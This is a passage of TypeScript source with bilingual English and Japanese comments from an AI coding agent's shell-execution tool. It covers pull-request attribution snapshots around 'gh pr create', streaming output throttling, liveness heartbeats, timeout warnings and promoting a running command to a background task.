    // 区別できない。ブランチ名とリポジトリの識別情報は、実行後に正当に変わりうるものを固定する —
    // コマンド途中のブランチ切り替えや origin の付け替えは、この実行が作っていない PR を解決してしまう。
    // 起動前に await するので、すべてのスナップショットはコマンドより厳密に前に取られる。
    let preRunPrSnapshot: BranchPullRequestSnapshot | undefined;
    let preRunBranch: string | undefined;
    let preRunRepoKeys: AttributionRepoKeys | undefined;
    let preRunGhEnv: Readonly<Record<string, string | undefined>> | undefined;
    // Both attribution legs must ask gh about the SAME directory, and that
    // directory is where the create runs — not necessarily where the shell
    // started. `cd <worktree> && gh pr create` without the `directory` param
    // otherwise snapshots the launch branch (no PR) and declines silently.
    // 帰属処理の両経路は「同じ」ディレクトリについて gh に問い合わせなければならず、そのディレクトリは
    // シェルの開始場所ではなく create が実行される場所である。`directory` パラメータ無しの
    // `cd <worktree> && gh pr create` は、そうしないと起動ブランチ（PR 無し）をスナップショットし、黙って見送る。
    let attributionDir = cwd;
    let ghPrCreateDirectory: GhPrCreateDirectory = { kind: 'launch' };
    if (
      !this.config.getShellExecutionSandbox?.() &&
      commandRunsGhPrCreate(commandToExecute)
    ) {
      ghPrCreateDirectory = await resolveGhPrCreateDirectory(
        commandToExecute,
        cwd,
      );
      if (ghPrCreateDirectory.kind === 'resolved') {
        attributionDir = ghPrCreateDirectory.directory;
      }
      // The verification legs must authenticate the way the create itself
      // does (inline GH_TOKEN with no ambient gh auth), or the gate's
      // advertised token shape binds nothing. The inline record is an
      // OVERLAY onto the full process env — the gh legs receive it as the
      // child's ENTIRE environment, so passed alone it would drop PATH and
      // HOME and fail every leg — and EVERY leg needs it, not just the
      // snapshot fetch.
      //
      // 日本語
      // 検証側の経路は、create 自体と同じ方法で認証しなければならない（ambient な gh 認証が無く、インラインの
      // GH_TOKEN を使う場合など）。そうしないと、ゲートが想定するトークン形式では何も紐付けられない。
      // インラインのレコードはプロセス環境全体への「上書き（overlay）」である — gh の各経路はこれを子プロセスの
      // 「環境全体」として受け取るので、単独で渡すと PATH や HOME が落ちてすべての経路が失敗する —
      // そして、スナップショット取得だけでなく「すべての」経路でこれが必要。
      // 【補足】`{ ...process.env, ...inlineEnv }` はスプレッド構文によるオブジェクトのマージ（後勝ち）。
      const inlineEnv = ghPrCreateInlineEnv(commandToExecute);
      preRunGhEnv = inlineEnv ? { ...process.env, ...inlineEnv } : undefined;
      [preRunPrSnapshot, preRunBranch, preRunRepoKeys] = await Promise.all([
        fetchCurrentBranchPullRequest(attributionDir, preRunGhEnv),
        fetchCurrentBranchName(attributionDir),
        fetchAttributionRepoKeys(attributionDir, preRunGhEnv),
      ]);
      // The derived directory returns `error` (no git repo there), or the
      // command names a DIFFERENT repository than the derived one's own
      // (`--repo` / `GH_REPO`). In both, snapshotting it hides a binding the
      // launch directory would have made, so re-point both legs at the launch
      // directory and re-snapshot there — what the parent commit always did.
      // An explicit repo naming the SAME key as the derived one (e.g.
      // `--repo o/r` in a worktree of o/r) is NOT a trigger: that is an
      // ordinary create and must keep attributing to the worktree.
      // `gh --repo` accepts `[HOST/]OWNER/REPO`, so the explicit value may or
      // may not carry a host while the derived keys always do. Canonicalise
      // BOTH sides to `host/owner/repo` (defaulting a host-less explicit value
      // to the derived host) before deciding they differ — comparing a bare
      // `o/r` against `github.com/o/r` would wrongly re-point a same-repo
      // create to the launch directory.
      //
      // 日本語
      // 導出したディレクトリが `error`（そこに git リポジトリが無い）を返す場合、またはコマンドが導出側自身とは
      // 「別の」リポジトリを指定している（`--repo` / `GH_REPO`）場合。どちらも、そこをスナップショットすると
      // 起動ディレクトリなら成立した紐付けが隠れてしまうので、両経路を起動ディレクトリに向け直して再度
      // スナップショットする — 親コミット（この機能以前）が常にしていた動作である。導出側と「同じ」キーを指す
      // 明示的なリポジトリ指定（例: o/r の worktree 内での `--repo o/r`）はきっかけにならない。それは通常の
      // create であり、worktree への帰属を維持しなければならない。
      // `gh --repo` は `[HOST/]OWNER/REPO` を受け付けるので、明示値にはホストが付く場合も付かない場合もあるが、
      // 導出側のキーには常にホストが付く。異なると判断する前に両側を `host/owner/repo` に正規化する
      // （ホスト無しの明示値は導出側のホストを既定とする）— 素の `o/r` と `github.com/o/r` を比較すると、
      // 同一リポジトリの create を誤って起動ディレクトリへ向け直してしまう。
      const derivedHost =
        preRunRepoKeys?.resolved?.split('/')[0] || 'github.com';
      const canonicalRepo = (spec: string): string => {
        const parts = spec.split('/').filter(Boolean);
        let key: string;
        if (parts.length >= 3) key = parts.slice(-3).join('/');
        else if (parts.length === 2)
          key = `${derivedHost}/${parts[0]}/${parts[1]}`;
        else key = spec;
        // GitHub repository identity is case-insensitive (gh compares owner and
        // repo lowercased, and repoKeyFromWebUrl lowercases the derived keys),
        // so `--repo O/R` must match a worktree of `o/r`.
        // GitHub のリポジトリ識別は大文字小文字を区別しない（gh は owner と repo を小文字化して比較し、
        // repoKeyFromWebUrl も導出キーを小文字化する）ので、`--repo O/R` は `o/r` の worktree に一致しなければならない。
        return key.toLowerCase();
      };
      const repoKeys = [
        preRunRepoKeys?.resolved,
        preRunRepoKeys?.parent,
      ].flatMap((key) => (key ? [canonicalRepo(key)] : []));
      const explicitRepo =
        (ghPrCreateDirectory.kind === 'resolved'
          ? ghPrCreateDirectory.repository
          : undefined) ??
        // A real --repo flag overrides env for gh, so it must win here too.
        // GITHUB_REPOSITORY is an Actions context variable, not gh's repo
        // override; treating it as one would strand a local-repo create.
        // 本物の --repo フラグは gh にとって環境変数より優先されるので、ここでも優先させる。
        // GITHUB_REPOSITORY は GitHub Actions のコンテキスト変数であって gh のリポジトリ上書きではない。
        // それを上書きとして扱うと、ローカルリポジトリでの create が取り残される。
        inlineEnv?.['GH_REPO'];
      // An errored gh answer inside a REAL repo still fails closed. Re-point
      // on error only when findGitRoot independently proves there is no repo;
      // otherwise a transient gh flake could bind an existing launch PR.
      // 「本物の」リポジトリ内で gh がエラーを返した場合は、引き続き安全側に倒す。エラー時に向け直すのは、
      // findGitRoot がリポジトリが無いことを独立に証明した場合だけ。そうしないと、gh の一時的な不調で
      // 起動ディレクトリの既存 PR を紐付けてしまいかねない。
      const targetsOtherRepo =
        (preRunPrSnapshot?.status === 'error' &&
          findGitRoot(attributionDir) === null) ||
        (explicitRepo !== undefined &&
          repoKeys.length > 0 &&
          !repoKeys.includes(canonicalRepo(explicitRepo)));
      if (attributionDir !== cwd && targetsOtherRepo) {
        attributionDir = cwd;
        [preRunPrSnapshot, preRunBranch, preRunRepoKeys] = await Promise.all([
          fetchCurrentBranchPullRequest(cwd, preRunGhEnv),
          fetchCurrentBranchName(cwd),
          fetchAttributionRepoKeys(cwd, preRunGhEnv),
        ]);
      }
    }

    // 【補足】ここからライブ出力（ストリーミング表示）の状態管理。
    // - cumulativeOutput: これまでの出力（プレーン文字列、または PTY 使用時は AnsiOutput = 行×装飾トークンの 2 次元配列）
    // - lastUpdateTime / trailingFlushTimer: UI 更新の間引き（スロットリング）用
    // - timeoutWarningTimer / showTimeoutWarning: タイムアウト直前警告用
    // - heartbeatTimer / lastOutputPerfTime: 無出力が続くときの生存通知（ハートビート）用
    let cumulativeOutput: string | AnsiOutput = '';
    let lastUpdateTime = Number.NEGATIVE_INFINITY;
    let isBinaryStream = false;
    let totalLines = 0;
    let totalBytes = 0;
    let trailingFlushTimer: ReturnType<typeof setTimeout> | null = null;
    let timeoutWarningTimer: ReturnType<typeof setTimeout> | null = null;
    let showTimeoutWarning = false;
    let heartbeatTimer: ReturnType<typeof setInterval> | null = null;
    let lastOutputPerfTime: number | null = null;

    const cancelTrailingFlush = () => {
      if (trailingFlushTimer !== null) {
        clearTimeout(trailingFlushTimer);
        trailingFlushTimer = null;
      }
    };

    const cancelTimeoutWarning = () => {
      if (timeoutWarningTimer !== null) {
        clearTimeout(timeoutWarningTimer);
        timeoutWarningTimer = null;
      }
    };

    const cancelHeartbeat = () => {
      if (heartbeatTimer !== null) {
        clearInterval(heartbeatTimer);
        heartbeatTimer = null;
      }
    };

    const doUpdate = () => {
      // Any path that emits an update supersedes a pending trailing flush —
      // cancel centrally so leading-edge text, ANSI, binary_detected, and
      // binary_progress branches all stay consistent without each having to
      // remember to clear the timer themselves.
      // 更新を出すどの経路も、保留中の末尾フラッシュより優先される。ここで一元的にキャンセルするので、
      // 先頭エッジのテキスト・ANSI・binary_detected・binary_progress の各分岐が個別にタイマー解除を
      // 覚えておかなくても一貫性が保たれる。
      cancelTrailingFlush();
      lastUpdateTime = Date.now();
      if (!updateOutput) return;
      const displayOutput = showTimeoutWarning
        ? appendForegroundTimeoutWarning(cumulativeOutput)
        : cumulativeOutput;
      if (typeof displayOutput === 'string') {
        updateOutput(displayOutput);
      } else {
        updateOutput({
          ansiOutput: displayOutput,
          totalLines,
          totalBytes,
          ...(this.params.timeout != null && {
            timeoutMs: this.params.timeout,
          }),
        });
      }
    };

    // If the command is aborted (user cancel or timeout) while a trailing
    // flush is pending, cancel the timer so we don't emit a stale frame
    // between the abort signal firing and the result promise settling.
    // The heartbeat stops here too: after abort, a "still running" signal
    // during the kill-to-settle window would be a lie.
    //
    // 日本語
    // 末尾フラッシュが保留中にコマンドが中断された（ユーザーのキャンセルまたはタイムアウト）場合は
    // タイマーをキャンセルし、中断シグナル発火から結果の Promise 確定までの間に古いフレームを出さないようにする。
    // ハートビートもここで止める。中断後、kill から確定までの間に「まだ実行中」と通知するのは嘘になるから。
    const onAbort = () => {
      cancelTrailingFlush();
      cancelTimeoutWarning();
      cancelHeartbeat();
    };
    combinedSignal.addEventListener('abort', onAbort, { once: true });

    // 【補足】タイムアウト直前警告のタイマーを仕掛ける。対話モードで、かつ Ctrl+B による昇格が可能な場合だけ
    // （警告文が「Ctrl+B でバックグラウンドへ」と案内するため）。発火時に再度条件を確認してから表示を更新する。
    const armTimeoutWarning = () => {
      if (
        !updateOutput ||
        combinedSignal.aborted ||
        !this.config.isInteractive() ||
        setPromoteAbortControllerCallback === undefined ||
        canPromoteForegroundShell?.() !== true ||
        timeoutSignalStartedAt === null
      ) {
        return;
      }
      const warningDelay = foregroundTimeoutWarningDelayFor(
        effectiveTimeout,
        Date.now() - timeoutSignalStartedAt,
      );
      if (warningDelay === null) {
        return;
      }
      timeoutWarningTimer = setTimeout(() => {
        timeoutWarningTimer = null;
        if (combinedSignal.aborted || canPromoteForegroundShell?.() !== true) {
          return;
        }
        showTimeoutWarning = true;
        doUpdate();
      }, warningDelay);
    };

    // 【補足】ShellExecutionService から届く出力イベントのハンドラ。イベント種別（判別可能なユニオン型）ごとに:
    // - 'data': 出力チャンク（累積済みの全体）を保存し、間引きしつつ UI を更新
    // - 'binary_detected' / 'binary_progress': バイナリ出力を検出したら表示を固定文言に切り替え、受信量だけ通知
    const onShellOutputEvent = (event: ShellOutputEvent) => {
      let shouldUpdate = false;

      switch (event.type) {
        case 'data':
          lastOutputPerfTime = performance.now();
          if (isBinaryStream) break;
          cumulativeOutput = event.chunk;
          // Stats are only consumed by the ANSI-output branch below,
          // so skip the per-chunk accounting for plain string chunks.
          // 統計値は下の ANSI 出力分岐でしか使わないので、プレーン文字列のチャンクでは集計を省く。
          if (Array.isArray(event.chunk)) {
            totalLines = event.chunk.length;
            totalBytes = event.chunk.reduce(
              (sum, line) =>
                sum +
                line.reduce(
                  (ls, token) => ls + Buffer.byteLength(token.text, 'utf-8'),
                  0,
                ),
              0,
            );
          }
          // ANSI output is already throttled and semantically deduped by
          // ShellExecutionService, so preserve its live responsiveness.
          // Plain text data can arrive in bursts and does not need every
          // chunk to force a React render; the final ToolResult still
          // carries the complete output after command completion.
          //
          // 日本語
          // ANSI 出力は ShellExecutionService ですでに間引き・意味的な重複排除が済んでいるので、ライブの
          // 応答性をそのまま保つ。プレーンテキストのデータはまとまって届くことがあり、チャンクごとに React の
          // 再描画を強制する必要は無い。最終的な ToolResult はコマンド完了後に完全な出力を持つ。
          if (Array.isArray(event.chunk)) {
            shouldUpdate = true;
          } else if (Date.now() - lastUpdateTime > OUTPUT_UPDATE_INTERVAL_MS) {
            shouldUpdate = true;
          } else if (trailingFlushTimer === null) {
            // Throttled: schedule a trailing flush so the last suppressed
            // chunk is still shown if the command goes quiet within the
            // window. The timer's callback reads `cumulativeOutput` by
            // closure, so subsequent suppressed chunks within the same
            // window don't need to reschedule — the latest value will be
            // emitted when the timer fires.
            //
            // 日本語
            // 間引き中: 末尾フラッシュを予約し、時間枠内にコマンドが静かになっても最後に抑制されたチャンクが
            // 表示されるようにする。タイマーのコールバックはクロージャ経由で `cumulativeOutput` を読むので、
            // 同じ時間枠内で後続のチャンクが抑制されても再予約は不要 — 発火時に最新の値が出力される。
            const remaining =
              OUTPUT_UPDATE_INTERVAL_MS - (Date.now() - lastUpdateTime);
            trailingFlushTimer = setTimeout(() => {
              trailingFlushTimer = null;
              doUpdate();
            }, remaining);
          }
          break;
        case 'binary_detected':
          isBinaryStream = true;
          cumulativeOutput = '[Binary output detected. Halting stream...]';
          shouldUpdate = true;
          break;
        case 'binary_progress':
          lastOutputPerfTime = performance.now();
          isBinaryStream = true;
          cumulativeOutput = `[Receiving binary output... ${formatMemoryUsage(
            event.bytesReceived,
          )} received]`;
          if (Date.now() - lastUpdateTime > OUTPUT_UPDATE_INTERVAL_MS) {
            shouldUpdate = true;
          }
          break;
        default: {
          throw new Error('An unhandled ShellOutputEvent was found.');
        }
      }

      if (shouldUpdate) {
        doUpdate();
      }
    };

    // Pre-allocate the promote artifacts (PR-2.5). Lazily created — no
    // disk I/O unless the user actually fires Ctrl+B / promote signal.
    // The handlers below close over these slots; once promote happens,
    // `handlePromotedForeground` populates them (opens the stream, sets
    // the shellId / onSettle wiring), and any onData chunks that the
    // service forwarded BEFORE handlePromotedForeground caught up land
    // in `postPromoteBuffer` and drain to the stream once it opens.
    //
    // 日本語
    // 昇格用の格納領域（PR-2.5）を事前に確保する。遅延生成なので、ユーザーが実際に Ctrl+B / 昇格シグナルを
    // 発火しない限りディスク I/O は発生しない。下のハンドラはこれらの領域をクロージャで参照する。昇格が起きると
    // `handlePromotedForeground` がそれらを埋め（ストリームを開き、shellId / onSettle の配線を設定）、
    // handlePromotedForeground が追いつく「前」にサービスが転送した onData チャンクは `postPromoteBuffer` に入り、
    // ストリームが開いた時点でそこへ流し込まれる。
    // 【補足】コメント中の `postPromoteBuffer` は、実装上は promoteArtifacts.buffer を指す。
    const promoteArtifacts: PromoteArtifacts = {
      buffer: [],
      stream: null,
      streamClosed: false,
      onSettleWired: null,
      settleQueued: null,
    };
    const postPromote: ShellPostPromoteHandlers = {
      onData: (event) => {
        if (event.type !== 'data') return;
        // ANSI structured chunks have no append semantics — coerce to
        // string. The output file is plain text; live ANSI updates are
        // owned by the foreground stream, which by promote-time has
        // already terminated.
        //
        // PR-2.5 wave-4: strip ANSI before writing so
        // the post-promote tail of `bg_xxx.output` matches the format
        // of the snapshot above (which is rendered terminal text, not
        // raw escape sequences) AND matches the regular
        // `executeBackground` path's `outputStream.write(stripAnsi(chunk))`
        // contract. Without this, an agent reading the file after a
        // promote would see plain text up to the promote moment, then
        // raw `\x1b[...m` color codes / cursor moves / clear-screen
        // sequences for any post-promote output — which is unreadable
        // and inconsistent.
        //
        // 日本語
        // ANSI の構造化チャンクには追記の意味論が無いので文字列に変換する。出力ファイルはプレーンテキストで、
        // ライブの ANSI 更新はフォアグラウンドのストリームの担当だが、昇格時点でそれはすでに終了している。
        //
        // PR-2.5 wave-4: 書き込み前に ANSI を除去する。これにより `bg_xxx.output` の昇格後の末尾部分が、
        // 上のスナップショット（生のエスケープシーケンスではなく描画済みの端末テキスト）と同じ形式になり、
        // 通常の `executeBackground` 経路の `outputStream.write(stripAnsi(chunk))` という約束とも一致する。
        // これが無いと、昇格後にファイルを読むエージェントには、昇格時点まではプレーンテキスト、その後の出力は
        // 生の `\x1b[...m` 色コード / カーソル移動 / 画面クリアのシーケンスが見え、読めず一貫性も無い。
        const rawChunk =
          typeof event.chunk === 'string'
            ? event.chunk
            : event.chunk
                .map((line) => line.map((tok) => tok.text).join(''))
                .join('\n');
        const chunk = stripAnsi(rawChunk);
        if (promoteArtifacts.stream) {
          try {
            promoteArtifacts.stream.write(chunk);
          } catch (err) {
            debugLogger.warn(
              `promote: postPromote stream.write failed: ${getErrorMessage(err)}`,
            );
          }
        } else if (promoteArtifacts.streamClosed) {
          // Stream-open already failed permanently — drop chunks
          // rather than buffer them. Without this guard the buffer
          // would grow without bound under a sustained child whose
          // output file we couldn't open.
          // ストリームのオープンがすでに恒久的に失敗している — チャンクはバッファせず捨てる。このガードが
          // 無いと、出力ファイルを開けないまま出力し続ける子プロセスでバッファが際限なく増える。
          debugLogger.debug(
            'promote: dropping post-promote chunk because output stream open failed',
          );
        } else {
          promoteArtifacts.buffer.push(chunk);
        }
      },
      onSettle: (info) => {
        if (promoteArtifacts.onSettleWired) {
          promoteArtifacts.onSettleWired(info);
        } else {
          // Service observed the child exit before handlePromotedForeground
          // finished registering. Queue the settle info — handlePromotedForeground
          // applies it as soon as the registry entry exists.
          // handlePromotedForeground が登録を終える前に、サービスが子プロセスの終了を観測した。settle 情報を
          // キューに積んでおき、レジストリのエントリができ次第 handlePromotedForeground が適用する。
          promoteArtifacts.settleQueued = info;
        }
      },
    };

    // 【補足】実際にプロセスを起動する。executeRuntimeShell（../sandbox/runtime-shell.ts）がサンドボックス設定に
    // 応じて ShellExecutionService 等へ振り分ける。rawCapture 指定時は PTY を使わず、バッファ上限を 64KiB に絞る。
    // 戻り値は { result: 完了を表す Promise, pid } のハンドル（起動直後に返り、完了は result を await して待つ）。
    let executionHandle;
    try {
      executionHandle = await executeRuntimeShell(
        this.config,
        commandToExecute,
        cwd,
        onShellOutputEvent,
        combinedSignal,
        rawCapture ? false : this.config.getShouldUseNodePtyShell(),
        {
          ...shellExecutionConfig,
          ...(rawCapture ? { maxBufferedOutputBytes: 64 * 1024 } : {}),
        },
        { postPromote, ...(rawCapture ? { rawCapture } : {}) },
      );
    } catch (err) {
      // ShellExecutionService.execute() can throw before resolving (e.g.
      // PTY dynamic import failure). Tear down the abort listener and any
      // (theoretically) scheduled trailing flush so nothing fires after we
      // re-throw to the caller.
      // ShellExecutionService.execute() は解決前に例外を投げることがある（例: PTY の動的 import 失敗）。
      // 呼び出し側へ再送出した後に何も発火しないよう、中断リスナーと（理論上ありうる）予約済みの
      // 末尾フラッシュを片付ける。
      cancelTrailingFlush();
      cancelTimeoutWarning();
      cancelHeartbeat();
      combinedSignal.removeEventListener('abort', onAbort);
      throw err;
    }
    const { result: resultPromise, pid } = executionHandle;

    if (pid) rawCapture?.setStarted(pid);

    if (pid && setPidCallback) {
      setPidCallback(pid);
    }
    const exposePromotion = pid !== undefined && !combinedSignal.aborted;
    if (exposePromotion) {
      setPromoteAbortControllerCallback?.(promoteAbortController);
    }
    armTimeoutWarning();

    // Bracket the execution-handle → settle wall-clock so the result builder below
    // can decide whether to append the long-run advisory. Captured AFTER
    // `await ShellExecutionService.execute(...)` returns its handle so
    // pre-spawn setup (PTY dynamic import via `getPty()`, ~50–200ms on
    // first call) is excluded — the elapsed should reflect the
    // command's actual runtime, not the tool call's total wall time. A
    // startup-stage abort can now return a handle with no process, in which
    // case this measures only the immediate aborted-result handoff.
    //
    // `performance.now()` (monotonic high-res, ms-precision) instead of
    // `Date.now()` so NTP corrections / VM clock drift between capture
    // and read can't make `elapsedMs` go negative (which would silently
    // skip the hint with no observable failure). Returned origin is
    // arbitrary but consistent across the two reads — only the
    // difference matters here.
    //
    // 日本語
    // 実行ハンドル取得から確定までの経過時間を計測し、下の結果組み立て処理が長時間実行の助言を追記するか
    // 判断できるようにする。`await ShellExecutionService.execute(...)` がハンドルを返した「後」に取得するので、
    // 起動前の準備（`getPty()` による PTY の動的 import。初回は 50〜200ms 程度）は除外される — 経過時間は
    // ツール呼び出し全体の時間ではなくコマンドの実際の実行時間を表すべきだから。起動段階での中断では
    // プロセスの無いハンドルが返ることがあり、その場合は中断結果の即時受け渡しだけを計測する。
    //
    // `Date.now()` ではなく `performance.now()`（単調増加・高分解能・ms 精度）を使うので、取得と読み取りの間の
    // NTP 補正や VM の時計ずれで `elapsedMs` が負になる（観測できない形で助言が黙ってスキップされる）ことはない。
    // 返る起点は任意だが 2 回の読み取りで一貫しており、ここで重要なのは差分だけである。
    const executionStartTime = performance.now();

    // Liveness heartbeat for silent commands: while no output has arrived
    // for a full interval, emit a small structured ShellProgressData through
    // the same updateOutput channel so headless consumers (ACP, stream-json)
    // can distinguish "still running" from a dead execution chain. Display
    // consumers ignore it. Both the idle gate and the reported durations use
    // the monotonic `performance.now()` clock (via `lastOutputPerfTime`,
    // falling back to spawn time before any output), so an NTP step can
    // neither skew the payload nor misfire the heartbeat. Started only
    // post-spawn so PTY init can't produce a heartbeat for a process that
    // doesn't exist yet.
    //
    // 日本語
    // 無出力コマンド向けの生存ハートビート: 1 区間まるごと出力が無い間、同じ updateOutput チャネルで小さな
    // 構造化データ ShellProgressData を送り、ヘッドレスの利用側（ACP、stream-json）が「まだ実行中」と
    // 「実行系が死んだ」を区別できるようにする。表示側の利用者はこれを無視する。アイドル判定と報告する時間は
    // どちらも単調増加の `performance.now()`（`lastOutputPerfTime` 経由。出力が来る前は起動時刻にフォールバック）
    // を使うので、NTP による時刻の飛びでペイロードが歪んだりハートビートが誤発火したりしない。起動後にだけ
    // 開始するので、PTY の初期化中に、まだ存在しないプロセスのハートビートが出ることはない。
    const heartbeatIntervalMs =
      this.config.getShellHeartbeatIntervalMs() ??
      DEFAULT_SHELL_HEARTBEAT_INTERVAL_MS;
    if (updateOutput && heartbeatIntervalMs > 0 && !combinedSignal.aborted) {
      heartbeatTimer = setInterval(() => {
        const now = performance.now();
        const idleSince = lastOutputPerfTime ?? executionStartTime;
        if (now - idleSince < heartbeatIntervalMs) return;
        updateOutput({
          type: 'shell_progress',
          elapsedMs: Math.round(now - executionStartTime),
          ...(lastOutputPerfTime !== null && {
            lastOutputAgeMs: Math.round(now - lastOutputPerfTime),
          }),
          // Stats are only maintained on the PTY/AnsiOutput path; omit
          // rather than report a misleading 0 on the plain-string path.
          // 統計値は PTY/AnsiOutput 経路でしか維持されないので、プレーン文字列経路で誤解を招く 0 を報告せず省略する。
          // 【補足】`...(条件 && { key })` は、条件が真のときだけプロパティを追加するスプレッドのイディオム。
          ...(totalLines > 0 && { totalLines }),
          ...(totalBytes > 0 && { totalBytes }),
          ...(effectiveTimeout > 0 && { timeoutMs: effectiveTimeout }),
        });
      }, heartbeatIntervalMs);
    }

    let result;
    try {
      result = await resultPromise;
      rawCapture?.setProcessResult(result);
    } finally {
      // Cancel any pending trailing flush — the command has settled (or
      // threw) and either the final ToolResult carries the complete output
      // or the caller will surface an error. Either way the timer must not
      // fire a stale frame after we've returned. `finally` covers both the
      // happy path and the (theoretical) reject path so no timer leaks.
      // 保留中の末尾フラッシュをキャンセルする — コマンドは確定した（または例外を投げた）ので、最終的な
      // ToolResult が完全な出力を持つか、呼び出し側がエラーを表示する。いずれにせよ、戻った後にタイマーが
      // 古いフレームを出してはならない。`finally` は正常経路と（理論上の）reject 経路の両方をカバーするので
      // タイマーはリークしない。
      cancelTrailingFlush();
      cancelTimeoutWarning();
      cancelHeartbeat();
      combinedSignal.removeEventListener('abort', onAbort);
      if (exposePromotion) setPromoteAbortControllerCallback?.(undefined);
    }

    // Background-promote path: the user pressed Ctrl+B (PR-3 wires the
    // keybind to `promoteAbortController.abort({ kind: 'background' })`),
    // ShellExecutionService skipped the kill, snapshotted the output up
    // to that moment, and resolved with `promoted: true`. Per #3831
    // design question 7, `result.aborted` is `false` for promoted
    // results, so this branch is checked BEFORE the `if (result.aborted)`
    // arm and falls through naturally to the success-shape arm if
    // promote didn't fire.
    //
    // What we do here:
    //   1. Generate a `bg_xxx` shell id + on-disk output path under the
    //      same project temp dir `executeBackground` uses.
    //   2. Write `result.output` (the snapshot ShellExecutionService
    //      built right before promote) to the file as the initial
    //      content. The agent / `/tasks` / dialog can `Read` this file.
    //   3. Register a `BackgroundShellEntry` with the existing pid +
    //      a FRESH `AbortController` whose abort listener kills the
    //      still-running child (mirroring `ShellExecutionService`'s
    //      SIGTERM → 200ms → SIGKILL cascade) and sync-marks the
    //      entry `cancelled`. `task_stop bg_xxx` and the dialog's
    //      `x` key route through `entry.abortController.abort()` →
    //      kill listener → child gets SIGTERM/SIGKILL. Reusing the
    //      already-aborted `promoteAbortController` would have made
    //      `task_stop` a no-op (Web `AbortController.abort()` is
    //      idempotent on already-aborted controllers per spec) — see
    //      `handlePromotedForeground` for the full rationale.
    //   4. Return a model-facing `ToolResult` with promote-flavored copy
    //      pointing the agent at `/tasks` / the Background tasks dialog
    //      / `task_stop` for follow-up.
    //
    // KNOWN LIMITATION (deferred to PR-2.5): post-promote, the
    // ShellExecutionService no longer streams output to the file (PR-1
    // detached its data listener as part of the ownership-transfer
    // contract), and there's no path for the registry entry to settle
    // when the underlying child exits naturally. The entry stays
    // `'running'` until `task_stop bg_xxx` or session shutdown
    // (`abortAll`) clears it. PR-2.5 will add post-promote stream
    // redirect (so /tasks shows live output) and a settle hook (so
    // natural exit transitions the entry to `completed`/`failed`).
    //
    // 日本語
    // バックグラウンド昇格の経路: ユーザーが Ctrl+B を押し（PR-3 がキーバインドを
    // `promoteAbortController.abort({ kind: 'background' })` に配線）、ShellExecutionService は kill を省略して
    // その時点までの出力をスナップショットし、`promoted: true` で解決した。#3831 の設計上の問い 7 により、
    // 昇格した結果では `result.aborted` は `false` なので、この分岐は `if (result.aborted)` の分岐より「前」に
    // 判定し、昇格が起きなければ自然に成功形の分岐へ進む。
    //
    // ここで行うこと:
    //   1. `executeBackground` と同じプロジェクト用一時ディレクトリの下に、`bg_xxx` のシェル ID と
    //      ディスク上の出力パスを生成する。
    //   2. `result.output`（昇格直前に ShellExecutionService が作ったスナップショット）を初期内容として
    //      ファイルに書く。エージェント / `/tasks` / ダイアログはこのファイルを `Read` できる。
    //   3. 既存の pid と「新しい」`AbortController` で `BackgroundShellEntry` を登録する。その abort リスナーは
    //      まだ実行中の子プロセスを kill し（`ShellExecutionService` の SIGTERM → 200ms → SIGKILL の段階と同じ）、
    //      エントリを同期的に `cancelled` にする。`task_stop bg_xxx` やダイアログの `x` キーは
    //      `entry.abortController.abort()` → kill リスナー → 子プロセスに SIGTERM/SIGKILL と伝わる。すでに中断済みの
    //      `promoteAbortController` を再利用すると `task_stop` が何もしなくなる（Web の `AbortController.abort()` は
    //      仕様上、中断済みのコントローラに対しては冪等）— 詳しい理由は `handlePromotedForeground` を参照。
    //   4. 昇格向けの文面を持つモデル向け `ToolResult` を返し、以後の操作に `/tasks` / バックグラウンドタスク
    //      ダイアログ / `task_stop` を案内する。
    //
    // 既知の制限（PR-2.5 に先送り）: 昇格後、ShellExecutionService はもう出力をファイルへストリームしない
    // （PR-1 が所有権移譲の約束の一部としてデータリスナーを外した）し、下層の子プロセスが自然終了したときに
    // レジストリのエントリを確定させる経路も無い。エントリは `task_stop bg_xxx` かセッション終了（`abortAll`）で
    // 消されるまで `'running'` のままになる。PR-2.5 で昇格後のストリーム転送（/tasks でライブ出力を表示）と
    // settle フック（自然終了でエントリを `completed`/`failed` に遷移）を追加する予定。
    // 【注意: 実装との差異】上の「既知の制限」は古い記述で、現在の実装では postPromote ハンドラ
    // （onData / onSettle）と PromoteArtifacts により、昇格後の出力転送と自然終了時の確定がすでに行われている。
    if (result.promoted) {
      // `handlePromotedForeground` takes over the still-running child
      // and this method returns before the registration block below —
      // hand the pre-spawn preHead over so a commit landed by the
      // promoted command can still register when the child settles
      // (#12514).
      // `handlePromotedForeground` がまだ実行中の子プロセスを引き継ぎ、このメソッドは下の登録ブロックより前に
      // 戻る — 昇格したコマンドが作ったコミットも子プロセス確定時に登録できるよう、起動前の preHead を引き渡す（#12514）。
      const promotedToolResult = await this.handlePromotedForeground(
        result,
        cwd,
        commandToExecute,
        promoteAbortController,
        promoteArtifacts,
        headBeforeCommand,
      );
      return promotedToolResult;
    }

    // A promote refused because the command already settled still carries
    // its full output and exit code — it runs the same binding gate as an
    // uninterrupted foreground run.
    // コマンドがすでに確定していたために拒否された昇格は、完全な出力と終了コードをまだ持っているので、
    // 中断されなかったフォアグラウンド実行と同じ紐付けゲート（bindGhPrCreate）を通す。
    const wasPromoteRefused =
      result.aborted &&
      getShellAbortReasonKind(combinedSignal.reason) === 'background';
    if ((!result.aborted || wasPromoteRefused) && result.exitCode === 0) {
      this.bindGhPrCreate(
        commandToExecute,
        result.output,
        attributionDir,
        preRunPrSnapshot,
        preRunBranch,
        preRunRepoKeys,
        preRunGhEnv,
      );
    }

    const abortReasonName = getAbortReasonName(combinedSignal);
    const wasTimeout =
      result.aborted &&
      effectiveTimeout > 0 &&
      abortReasonName === 'TimeoutError';
    const timeoutSummary = wasTimeout
      ? `Command timed out after ${effectiveTimeout}ms before it could complete.`
      : undefined;

    let llmContent = '';
    if (result.aborted) {
      if (wasTimeout) {
        llmContent = timeoutSummary!;
        if (result.output.trim()) {
          llmContent += ` Below is the output before it timed out:\n${result.output}`;
        } else {
          llmContent += ' There was no output before it timed out.';
        }
      } else if (wasPromoteRefused) {
        // The user pressed Ctrl+B (promote) but the service refused —
        // typically the child had already terminated by the time the
        // signal was checked. Treat as a benign race: report what
        // actually happened (the run completed, just without the
        // promote handoff) rather than as a cancellation or timeout.
        // ユーザーが Ctrl+B（昇格）を押したがサービスが拒否した — 通常、シグナル確認の時点で子プロセスが
        // すでに終了していた場合。無害な競合として扱い、キャンセルやタイムアウトではなく実際に起きたこと
        // （実行は完了したが、昇格の引き継ぎは無かった）を報告する。
        llmContent =
          'Command finished before the background-promote request could be honoured (the child had already exited).';
        if (result.output.trim()) {
